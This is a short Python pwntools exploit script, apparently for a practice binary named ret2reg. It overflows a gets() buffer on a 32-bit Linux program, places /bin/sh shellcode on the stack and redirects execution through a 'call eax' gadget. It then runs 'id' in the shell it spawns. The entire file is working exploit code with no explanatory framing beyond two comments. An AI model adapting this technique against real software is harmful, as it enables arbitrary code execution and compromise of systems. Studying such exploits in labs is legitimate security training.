#!/usr/bin/env python3
# ret2reg
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2reg"
OFFSET = 108

elf = ELF(BIN)
shellcode = asm(shellcraft.sh())
call_eax = next(elf.search(b"\xff\xd0", executable=True))   # call eax

log.success("call eax = %#x, shellcode = %d bytes" % (call_eax, len(shellcode)))
log.info("gets() leaves the buffer address in eax: that is the stack input")

payload = shellcode.ljust(OFFSET, b"\x90") + p32(call_eax)

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)

p.sendline(b"id; echo RET2REG_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
